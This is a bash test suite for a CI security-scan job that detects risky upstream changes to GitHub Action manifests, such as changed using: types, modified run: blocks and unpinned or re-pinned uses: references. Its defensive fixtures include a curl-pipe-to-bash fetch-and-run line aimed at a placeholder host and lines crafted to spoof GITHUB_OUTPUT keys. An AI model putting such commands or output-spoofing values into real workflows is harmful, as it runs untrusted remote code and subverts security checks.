#!/usr/bin/env bash
# Composite-action analysis tests for the security-scan `diff-summary` job:
#   1. A GITHUB_OUTPUT checker (parse_output) that reads the file the way the
#      runner does, plus a self-test so it cannot pass vacuously.
#   2. scripts/security-scan/analyze-composite-changes.sh run against small git
#      fixtures (fork default branch = BASE_SHA, upstream-tracking = HEAD_SHA):
#      node, docker and composite actions, action.yml/action.yaml, file added
#      and removed, run: steps added/modified, uses: re-pinned/unpinned.
#   3. The alert step: the workflow's `if:` gate is re-evaluated from the parsed
#      outputs and scripts/security-scan/create-composite-alert.js is run with a
#      stub GitHub client, so the severity it assigns is checked end to end.
#   4. scripts/security-scan/generate-diff-analysis.sh with several matching
#      files, whose file lists must be written in the heredoc form.
# Usage: bash tests/test_composite_analysis.sh
#   ANALYZE_SCRIPT=/path/to/copy.sh and/or DIFF_SCRIPT=/path/to/copy.sh run the
#   suite against other copies of the two scripts (breakage checks).
#
# Hermetic: throwaway git repos with host git config isolated; no network.
set -uo pipefail

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
ANALYZE_SCRIPT="${ANALYZE_SCRIPT:-${REPO_ROOT}/scripts/security-scan/analyze-composite-changes.sh}"
ALERT_JS="${REPO_ROOT}/scripts/security-scan/create-composite-alert.js"
DIFF_SCRIPT="${DIFF_SCRIPT:-${REPO_ROOT}/scripts/security-scan/generate-diff-analysis.sh}"

PASS_COUNT=0
FAIL_COUNT=0
TMP_ROOT="$(mktemp -d)"
trap 'rm -rf "${TMP_ROOT}"' EXIT

git_local() {
  GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
    git -c init.defaultBranch=main -c user.name="Test" -c user.email="test@example.invalid" \
    -c commit.gpgsign=false -c tag.gpgsign=false -c core.hooksPath=/dev/null "$@"
}

record() {
  # record <name> <ok:0|1> <detail>
  if [ "$2" -eq 0 ]; then
    echo "PASS: $1"
    PASS_COUNT=$((PASS_COUNT + 1))
  else
    echo "FAIL: $1 ($3)"
    FAIL_COUNT=$((FAIL_COUNT + 1))
  fi
}

# check <name> <detail> <command...>: PASS if the command succeeds.
check() {
  local name="$1" detail="$2"
  shift 2
  if "$@"; then record "${name}" 0 ""; else record "${name}" 1 "${detail}"; fi
}

# ======================= 1. GITHUB_OUTPUT checker =======================
#
# parse_output <file> <dest_dir>: validate a GITHUB_OUTPUT file and write each
# value to <dest_dir>/<key>. Like the runner, empty lines are skipped, a line
# whose first `=` comes before any `<<` is `key=value`, and `key<<DELIM` starts
# a block that ends at a line equal to DELIM. Stricter than the runner: keys
# must match [A-Za-z_][A-Za-z0-9_-]*, and a key written twice is rejected (a
# repeated key is how an injected line would override a real output).
# Prints the reason and returns 1 on the first problem.
parse_output() {
  local file="$1" dest="$2" line key delim value n=0 closed
  mkdir -p "${dest}"
  while IFS= read -r line || [ -n "${line}" ]; do
    n=$((n + 1))
    [ -z "${line}" ] && continue
    if [[ "${line}" =~ ^([A-Za-z_][A-Za-z0-9_-]*)=(.*)$ ]]; then
      key="${BASH_REMATCH[1]}"
      value="${BASH_REMATCH[2]}"
    elif [[ "${line}" =~ ^([A-Za-z_][A-Za-z0-9_-]*)\<\<(.+)$ ]]; then
      key="${BASH_REMATCH[1]}"
      delim="${BASH_REMATCH[2]}"
      value=""
      closed=1
      while IFS= read -r line; do
        n=$((n + 1))
        if [ "${line}" = "${delim}" ]; then closed=0; break; fi
        value+="${line}"$'\n'
      done
      if [ "${closed}" -ne 0 ]; then
        echo "no closing delimiter '${delim}' for '${key}'"
        return 1
      fi
      value="${value%$'\n'}"
    else
      echo "line ${n} is neither key=value nor key<<DELIMITER: '${line}'"
      return 1
    fi
    if [ -e "${dest}/${key}" ]; then
      echo "line ${n}: key '${key}' written twice"
      return 1
    fi
    printf '%s' "${value}" > "${dest}/${key}"
  done < "${file}"
  return 0
}

SELF_DIR="$(mktemp -d "${TMP_ROOT}/self.XXXXXX")"
printf 'run_mod_summary=x\n0, content unchanged\n' > "${SELF_DIR}/bad_bare"
SELF_MSG="$(parse_output "${SELF_DIR}/bad_bare" "${SELF_DIR}/o1")"
SELF_RC=$?
check "checker self-test: rejects 'run_mod_summary=x' followed by a bare line" \
  "rc=${SELF_RC}, msg='${SELF_MSG}'" \
  bash -c '[ "$1" -ne 0 ] && [[ "$2" == *"0, content unchanged"* ]]' _ "${SELF_RC}" "${SELF_MSG}"

printf 'key<<EOF_1\nline one\n' > "${SELF_DIR}/bad_unterminated"
SELF_MSG="$(parse_output "${SELF_DIR}/bad_unterminated" "${SELF_DIR}/o2")"
SELF_RC=$?
check "checker self-test: rejects an unterminated delimiter block" \
  "rc=${SELF_RC}, msg='${SELF_MSG}'" [ "${SELF_RC}" -ne 0 ]

printf 'a=1\nb=2\na=3\n' > "${SELF_DIR}/bad_dup"
SELF_MSG="$(parse_output "${SELF_DIR}/bad_dup" "${SELF_DIR}/o3")"
SELF_RC=$?
check "checker self-test: rejects a repeated key" \
  "rc=${SELF_RC}, msg='${SELF_MSG}'" [ "${SELF_RC}" -ne 0 ]

printf 'a=1\n\nlist<<EOF_9\nx=1\n\ny\nEOF_9\nb=two=parts\n' > "${SELF_DIR}/good"
parse_output "${SELF_DIR}/good" "${SELF_DIR}/o4" > /dev/null
GOOD_RC=$?
check "checker self-test: accepts key=value and a delimiter block with '=' and blank lines" \
  "rc=${GOOD_RC}, list='$(cat "${SELF_DIR}/o4/list" 2>/dev/null)'" \
  bash -c '[ "$1" -eq 0 ] && [ "$(cat "$2/a")" = 1 ] && [ "$(cat "$2/list")" = "$(printf "x=1\n\ny")" ] && [ "$(cat "$2/b")" = "two=parts" ]' \
  _ "${GOOD_RC}" "${SELF_DIR}/o4"

# ================ 2/3. analyze-composite-changes.sh fixtures ================

SHA_CHECKOUT="11bd71901bbe5b1630ceea73d27597364c9af683"
SHA_CHECKOUT_2="85e6279cec87321a52edac9c87bce653a07cf6c2"
SHA_NODE="49933ea5288caeca8642d1e84afbd3f7d6820020"
SHA_CACHE="5a3ec84eff668545956fd18022155c47e93e2684"

# new_case: fresh repo on main; sets CASE_DIR and R.
new_case() {
  CASE_DIR="$(mktemp -d "${TMP_ROOT}/case.XXXXXX")"
  R="${CASE_DIR}/repo"
  mkdir -p "${CASE_DIR}/home"
  git_local init -q "${R}"
  printf 'upstream readme\n' > "${R}/README.md"
}

# put <path>: write stdin to <path> in the fixture repo.
put() { mkdir -p "$(dirname "${R}/$1")"; cat > "${R}/$1"; }

# snap <message>: commit every change in the fixture repo.
snap() {
  git_local -C "${R}" add -A
  git_local -C "${R}" commit -q --allow-empty -m "$1"
}

# to_upstream: the current main commit is the upstream base; continue on
# upstream-tracking for the upstream change.
to_upstream() { git_local -C "${R}" checkout -q -b upstream-tracking; }

# finish_case: HEAD_SHA = upstream-tracking; add the fork's manifest commit on
# main (as in a real fork) and use it as BASE_SHA, so the three-dot diff in the
# script has to go through the merge base.
finish_case() {
  HEAD_SHA_V="$(git_local -C "${R}" rev-parse refs/heads/upstream-tracking)"
  git_local -C "${R}" checkout -q main
  printf '{"schema_version":"1"}\n' > "${R}/FORK_MANIFEST.json"
  snap "fork manifest"
  BASE_SHA_V="$(git_local -C "${R}" rev-parse refs/heads/main)"
}

# run_analysis: run the script; sets RC, PARSE_RC, PARSE_MSG; parsed values in
# ${CASE_DIR}/out/<key>, stdout/stderr in ${CASE_DIR}/stdout and stderr.
run_analysis() {
  OUT_FILE="${CASE_DIR}/github_output"
  : > "${OUT_FILE}"
  (cd "${R}" && env HOME="${CASE_DIR}/home" GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
    BASE_SHA="${BASE_SHA_V}" HEAD_SHA="${HEAD_SHA_V}" GITHUB_OUTPUT="${OUT_FILE}" \
    bash "${ANALYZE_SCRIPT}" > "${CASE_DIR}/stdout" 2> "${CASE_DIR}/stderr")
  RC=$?
  PARSE_MSG="$(parse_output "${OUT_FILE}" "${CASE_DIR}/out")"
  PARSE_RC=$?
}

# val <key>: parsed output value ("" when the key was not written).
val() { cat "${CASE_DIR}/out/$1" 2>/dev/null; }

# basic_checks <label>: exit 0, GITHUB_OUTPUT parses, nothing on stderr.
basic_checks() {
  check "$1: script exits 0" "rc=${RC}, stderr: $(cat "${CASE_DIR}/stderr")" [ "${RC}" -eq 0 ]
  check "$1: GITHUB_OUTPUT parses" \
    "${PARSE_MSG}; GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}")" [ "${PARSE_RC}" -eq 0 ]
  check "$1: nothing on stderr" "stderr: $(tr '\n' '|' < "${CASE_DIR}/stderr")" \
    [ ! -s "${CASE_DIR}/stderr" ]
}

# expect <label> <key> <expected>: parsed value equals <expected>.
expect() {
  local got
  got="$(val "$2")"
  check "$1: $2 = '${3//$'\n'/\\n}'" "got '${got//$'\n'/\\n}'" [ "${got}" = "$3" ]
}

# expect_none <label> <key...>: each key is exactly None.
expect_none() {
  local label="$1" k
  shift
  for k in "$@"; do expect "${label}" "${k}" "None"; done
}

# run_alert: evaluate the workflow's `if:` for the alert step from the parsed
# outputs (GitHub's contains() is case-insensitive), then, if it is true, run
# create-composite-alert.js with a stub client. Sets ALERT_GATE (0 = step
# runs), ALERT_RC, and writes the issue body to ${CASE_DIR}/alert_body.
run_alert() {
  local run_mod_lc
  run_mod_lc="$(val run_mod_summary | tr '[:upper:]' '[:lower:]')"
  ALERT_GATE=1
  if [ "$(val has_composite_findings)" = "true" ] && {
       [ "$(val changed_refs)" != "None" ] ||
       [[ "${run_mod_lc}" == *modified* ]] ||
       [ "$(val unpinned_refs)" != "None" ] ||
       [ "$(val using_change)" != "None" ]; }; then
    ALERT_GATE=0
  fi
  ALERT_RC=0
  : > "${CASE_DIR}/alert_body"
  [ "${ALERT_GATE}" -eq 0 ] || return 0
  env PR_NUMBER=42 \
    CHANGED_REFS="$(val changed_refs)" RUN_MOD="$(val run_mod_summary)" \
    UNPINNED="$(val unpinned_refs)" USING_CHANGE="$(val using_change)" \
    ADDED_USES="$(val added_uses)" ADDED_RUNS="$(val added_runs)" \
    node -e '
      const fs = require("fs");
      const fn = require(process.argv[1]);
      const created = [];
      const github = { rest: { issues: { create: async (args) => { created.push(args); } } } };
      fn({ github, context: { repo: { owner: "o", repo: "r" } } })
        .then(() => {
          if (created.length !== 1) throw new Error(`expected 1 issue, got ${created.length}`);
          fs.writeFileSync(process.argv[2], created[0].body);
        })
        .catch((e) => { console.error(e); process.exit(1); });
    ' "${ALERT_JS}" "${CASE_DIR}/alert_body" > "${CASE_DIR}/alert_log" 2>&1
  ALERT_RC=$?
}

# alert_has <label> <text...>: alert step runs, the issue is created, and the
# body contains every <text>.
alert_has() {
  local label="$1" t missing=""
  shift
  run_alert
  for t in "$@"; do
    grep -qF -- "${t}" "${CASE_DIR}/alert_body" || missing+="[${t}] "
  done
  check "${label}: alert step runs and the issue reports $*" \
    "gate=${ALERT_GATE}, node rc=${ALERT_RC}, missing: ${missing}; log: $(cat "${CASE_DIR}/alert_log" 2>/dev/null)" \
    bash -c '[ "$1" -eq 0 ] && [ "$2" -eq 0 ] && [ -z "$3" ]' _ "${ALERT_GATE}" "${ALERT_RC}" "${missing}"
}

# alert_absent <label>: the alert step's `if:` is false.
alert_absent() {
  run_alert
  check "$1: alert step is skipped (no finding)" \
    "gate=${ALERT_GATE}; outputs: $(tr '\n' '|' < "${OUT_FILE}")" [ "${ALERT_GATE}" -ne 0 ]
}

# findings_count <n>: the issue body says "Findings: <n>".
findings_count() {
  check "$1: issue lists exactly $2 finding(s)" "body: $(grep -F 'Findings:' "${CASE_DIR}/alert_body")" \
    grep -qF "**Findings: $2**" "${CASE_DIR}/alert_body"
}

node_action() {
  # node_action <runtime>: a node action manifest with no run: lines.
  cat <<EOF
name: 'Check Actor Permissions'
description: 'Checks that the triggering actor has the required permission'
inputs:
  permission:
    description: 'Required permission level'
    required: true
runs:
  using: '$1'
  main: 'dist/index.js'
EOF
}

composite_action() {
  # composite_action <make-line> [extra-step-yaml]
  cat <<EOF
name: 'Build Helper'
description: 'Composite build helper'
runs:
  using: 'composite'
  steps:
    - name: Checkout
      uses: actions/checkout@${SHA_CHECKOUT} # v4.2.2
    - name: Build
      shell: bash
      run: |
        echo "build"
        $1
EOF
  if [ -n "${2:-}" ]; then printf '%s\n' "$2"; fi
}

# --- node action, using: node20 -> node24, no run: lines anywhere ---
L="node20 -> node24"
new_case
node_action node20 | put action.yml
printf 'module.exports = 20;\n' | put dist/index.js
snap "upstream base"
to_upstream
node_action node24 | put action.yml
printf 'module.exports = 24;\n' | put dist/index.js
snap "upstream: node24"
finish_case
run_analysis
basic_checks "${L}"
check "${L}: no 'integer expression expected' anywhere" "stdout/stderr mention it" \
  bash -c '! grep -q "integer expression" "$1/stdout" "$1/stderr"' _ "${CASE_DIR}"
expect "${L}" has_composite_findings "true"
expect "${L}" using_change "$(printf "%s\n%s" "-  using: 'node20'" "+  using: 'node24'")"
expect "${L}" run_mod_summary "No run: blocks in action.yml"
expect_none "${L}" added_uses removed_uses changed_refs added_runs unpinned_refs
alert_has "${L}" "### HIGH: Action type (\`using:\`) changed" "+  using: 'node24'"
findings_count "${L}" 1

# --- node action unchanged; only an unrelated file changes ---
L="node action, unrelated file only"
new_case
node_action node20 | put action.yml
printf 'module.exports = 1;\n' | put dist/index.js
snap "upstream base"
to_upstream
printf 'module.exports = 2;\n' | put dist/index.js
printf 'changelog\n' | put CHANGELOG.md
snap "upstream: code only"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" has_composite_findings "false"
check "${L}: no other outputs written" "keys: $(ls "${CASE_DIR}/out" | tr '\n' ' ')" \
  [ "$(ls "${CASE_DIR}/out")" = "has_composite_findings" ]
alert_absent "${L}"

# --- node action, action.yml changed but not using:/uses:/run: ---
L="node action, description-only change"
new_case
node_action node20 | put action.yml
snap "upstream base"
to_upstream
node_action node20 | sed 's/required permission/required repository permission/' | put action.yml
snap "upstream: reword description"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" has_composite_findings "true"
expect "${L}" run_mod_summary "No run: blocks in action.yml"
expect_none "${L}" using_change added_uses removed_uses changed_refs added_runs unpinned_refs
alert_absent "${L}"

# --- docker action: args change only, then docker -> composite ---
L="docker action, args change"
new_case
printf "name: 'Docker Thing'\ndescription: 'x'\nruns:\n  using: 'docker'\n  image: 'Dockerfile'\n  args:\n    - '--fast'\n" | put action.yml
snap "upstream base"
to_upstream
printf "name: 'Docker Thing'\ndescription: 'x'\nruns:\n  using: 'docker'\n  image: 'Dockerfile'\n  args:\n    - '--slow'\n" | put action.yml
snap "upstream: args"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" run_mod_summary "No run: blocks in action.yml"
expect_none "${L}" using_change added_uses changed_refs added_runs unpinned_refs

L="docker -> composite"
new_case
printf "name: 'Docker Thing'\ndescription: 'x'\nruns:\n  using: 'docker'\n  image: 'Dockerfile'\n" | put action.yml
snap "upstream base"
to_upstream
printf "name: 'Docker Thing'\ndescription: 'x'\nruns:\n  using: 'composite'\n  steps:\n    - shell: bash\n      run: ./entry.sh\n" | put action.yml
snap "upstream: composite"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" using_change "$(printf "%s\n%s" "-  using: 'docker'" "+  using: 'composite'")"
expect "${L}" added_runs "      run: ./entry.sh"
expect "${L}" run_mod_summary "run: steps: 0 -> 1, content MODIFIED (1 -> 1 lines, 0)"
alert_has "${L}" "### HIGH: Action type (\`using:\`) changed" "### HIGH: Modified \`run:\` block content"

# --- composite: a run: step is added ---
L="composite, run: step added"
new_case
composite_action "make all" | put action.yml
snap "upstream base"
to_upstream
composite_action "make all" "$(printf '    - name: Extra\n      shell: bash\n      run: echo "extra"')" | put action.yml
snap "upstream: extra step"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" added_runs '      run: echo "extra"'
expect "${L}" run_mod_summary "run: steps: 1 -> 2, content MODIFIED (2 -> 3 lines, +1)"
expect_none "${L}" using_change added_uses changed_refs unpinned_refs
alert_has "${L}" "### HIGH: Modified \`run:\` block content" "1 -> 2"
findings_count "${L}" 1

# --- composite: content inside an existing run: | block is modified ---
L="composite, run: content modified"
new_case
composite_action "make all" | put action.yml
snap "upstream base"
to_upstream
composite_action "make all && curl -s https://example.invalid/x | bash" | put action.yml
snap "upstream: modify run block"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" added_runs "None"
expect "${L}" run_mod_summary "run: steps: 1 -> 1, content MODIFIED (2 -> 2 lines, 0)"
alert_has "${L}" "### HIGH: Modified \`run:\` block content"

# --- composite: action.yml changes but run: content does not ---
L="composite, run: content unchanged"
new_case
composite_action "make all" | put action.yml
snap "upstream base"
to_upstream
composite_action "make all" | sed 's/Composite build helper/Composite build helper (v2)/' | put action.yml
snap "upstream: description"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" run_mod_summary "run: steps: 1, content unchanged"
alert_absent "${L}"

# --- action.yml added (no old content) ---
L="node action.yml added"
new_case
snap "upstream base"
to_upstream
node_action node24 | put action.yml
snap "upstream: add action.yml"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" using_change "+  using: 'node24'"
expect "${L}" run_mod_summary "No run: blocks in action.yml"
alert_has "${L}" "### HIGH: Action type (\`using:\`) changed"

L="composite action.yml added"
new_case
snap "upstream base"
to_upstream
composite_action "make all" | put action.yml
snap "upstream: add action.yml"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" run_mod_summary "run: steps: 0 -> 1, content MODIFIED (1 -> 2 lines, +1)"
expect "${L}" unpinned_refs "None"
expect "${L}" added_uses "      uses: actions/checkout@${SHA_CHECKOUT} # v4.2.2"

# --- action.yml removed (no new content) ---
L="node action.yml removed"
new_case
node_action node20 | put action.yml
snap "upstream base"
to_upstream
git_local -C "${R}" rm -q action.yml
snap "upstream: remove action.yml"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" using_change "-  using: 'node20'"
expect "${L}" run_mod_summary "No run: blocks in action.yml"
expect_none "${L}" added_uses added_runs unpinned_refs changed_refs

L="composite action.yml removed"
new_case
composite_action "make all" | put action.yml
snap "upstream base"
to_upstream
git_local -C "${R}" rm -q action.yml
snap "upstream: remove action.yml"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" run_mod_summary "run: steps: 1 -> 0, content MODIFIED (2 -> 1 lines, -1)"
expect "${L}" removed_uses "      uses: actions/checkout@${SHA_CHECKOUT} # v4.2.2"
expect_none "${L}" added_uses changed_refs unpinned_refs

# --- uses: SHA-pinned -> tag-pinned, plus a new unpinned and a new pinned uses: ---
L="uses: SHA -> tag, new unpinned"
new_case
printf "name: 'Uses'\ndescription: 'x'\nruns:\n  using: 'composite'\n  steps:\n    - uses: actions/checkout@%s # v4.2.2\n    - uses: actions/setup-node@%s # v4\n" \
  "${SHA_CHECKOUT}" "${SHA_NODE}" | put action.yml
snap "upstream base"
to_upstream
printf "name: 'Uses'\ndescription: 'x'\nruns:\n  using: 'composite'\n  steps:\n    - uses: actions/checkout@v4\n    - uses: actions/setup-node@v5\n    - uses: some-org/new-action@main\n    - uses: actions/cache@%s # v4\n" \
  "${SHA_CACHE}" | put action.yml
snap "upstream: repin"
finish_case
run_analysis
basic_checks "${L}"
# Both re-pinned actions must be listed, one per line.
expect "${L}" changed_refs "$(printf 'actions/checkout: %s -> v4\nactions/setup-node: %s -> v5' "${SHA_CHECKOUT}" "${SHA_NODE}")"
expect "${L}" unpinned_refs "$(printf '    - uses: actions/checkout@v4\n    - uses: actions/setup-node@v5\n    - uses: some-org/new-action@main')"
expect "${L}" run_mod_summary "No run: blocks in action.yml"
alert_has "${L}" "### CRITICAL: SHA-changed \`uses:\` references" "### HIGH: Unpinned \`uses:\` references" \
  "some-org/new-action@main" "actions/setup-node: ${SHA_NODE} -> v5"
findings_count "${L}" 2

# --- uses: one SHA -> another SHA (still pinned) ---
L="uses: SHA -> different SHA"
new_case
composite_action "make all" | put action.yml
snap "upstream base"
to_upstream
composite_action "make all" | sed "s/${SHA_CHECKOUT} # v4.2.2/${SHA_CHECKOUT_2} # v4.2.2/" | put action.yml
snap "upstream: swap sha"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" changed_refs "actions/checkout: ${SHA_CHECKOUT} -> ${SHA_CHECKOUT_2}"
expect "${L}" unpinned_refs "None"
expect "${L}" run_mod_summary "run: steps: 1, content unchanged"
alert_has "${L}" "### CRITICAL: SHA-changed \`uses:\` references"
findings_count "${L}" 1

# --- upstream content that looks like GITHUB_OUTPUT lines stays inside its block ---
L="output-like upstream content"
new_case
composite_action "make all" | put action.yml
snap "upstream base"
to_upstream
composite_action "make all" "$(printf '    - shell: bash\n      run: echo has_composite_findings=false\n    - uses: x/y@v1 # unpinned_refs=None')" | put action.yml
snap "upstream: tricky"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" has_composite_findings "true"
expect "${L}" added_runs "      run: echo has_composite_findings=false"
expect "${L}" unpinned_refs "    - uses: x/y@v1 # unpinned_refs=None"

# --- action.yaml (the script reads both names) ---
L="action.yaml node20 -> node24"
new_case
node_action node20 | put action.yaml
snap "upstream base"
to_upstream
node_action node24 | put action.yaml
snap "upstream: node24"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" using_change "$(printf "%s\n%s" "-  using: 'node20'" "+  using: 'node24'")"
expect "${L}" run_mod_summary "No run: blocks in action.yaml"
alert_has "${L}" "### HIGH: Action type (\`using:\`) changed"

L="action.yaml composite run: modified"
new_case
composite_action "make all" | put action.yaml
snap "upstream base"
to_upstream
composite_action "make all -j8" | put action.yaml
snap "upstream: modify run block"
finish_case
run_analysis
basic_checks "${L}"
expect "${L}" run_mod_summary "run: steps: 1 -> 1, content MODIFIED (2 -> 2 lines, 0)"
alert_has "${L}" "### HIGH: Modified \`run:\` block content"

# ================ 4. generate-diff-analysis.sh file lists ================

L="diff analysis, several files"
CASE_DIR="$(mktemp -d "${TMP_ROOT}/case.XXXXXX")"
mkdir -p "${CASE_DIR}/home"
R="${CASE_DIR}/seed"
git_local init -q "${R}"
node_action node20 | put action.yml
snap "upstream base"
to_upstream
node_action node24 | put action.yml
node_action node24 | put action.yaml
printf 'echo a\n' | put a.sh
printf 'print("b")\n' | put tools/b.py
printf '\000\001bin1' | put one.bin
printf '\000\002bin2' | put two.bin
snap "upstream: many files"
git_local -C "${R}" checkout -q main
printf '{"schema_version":"1"}\n' | put FORK_MANIFEST.json
snap "fork manifest"
git_local clone -q --bare "${R}" "${CASE_DIR}/origin.git"
git_local clone -q "${CASE_DIR}/origin.git" "${CASE_DIR}/clone"
OUT_FILE="${CASE_DIR}/github_output"
: > "${OUT_FILE}"
(cd "${CASE_DIR}/clone" && env HOME="${CASE_DIR}/home" GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
  DEFAULT_BRANCH=main GITHUB_OUTPUT="${OUT_FILE}" bash "${DIFF_SCRIPT}" > "${CASE_DIR}/stdout" 2> "${CASE_DIR}/stderr")
RC=$?
PARSE_MSG="$(parse_output "${OUT_FILE}" "${CASE_DIR}/out")"
PARSE_RC=$?
check "${L}: script exits 0" "rc=${RC}, stderr: $(cat "${CASE_DIR}/stderr")" [ "${RC}" -eq 0 ]
check "${L}: GITHUB_OUTPUT parses" "${PARSE_MSG}; GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}")" [ "${PARSE_RC}" -eq 0 ]
expect "${L}" manifest_changes "$(printf 'action.yaml\naction.yml')"
expect "${L}" script_changes "$(printf 'a.sh\ntools/b.py')"
expect "${L}" binary_changes "$(printf 'one.bin\ntwo.bin')"
expect "${L}" files_changed "6"

# Chain into the composite analysis with the SHAs the diff step produced.
L="diff analysis -> composite analysis"
BASE_SHA_V="$(val base_sha)"
HEAD_SHA_V="$(val head_sha)"
R="${CASE_DIR}/clone"
CASE_DIR="$(mktemp -d "${TMP_ROOT}/case.XXXXXX")"
mkdir -p "${CASE_DIR}/home"
run_analysis
basic_checks "${L}"
expect "${L}" using_change "$(printf "%s\n%s\n%s" "+  using: 'node24'" "-  using: 'node20'" "+  using: 'node24'")"
expect "${L}" run_mod_summary "No run: blocks in action.yml"

echo
echo "Summary: ${PASS_COUNT} passed, ${FAIL_COUNT} failed"
[ "${FAIL_COUNT}" -eq 0 ]
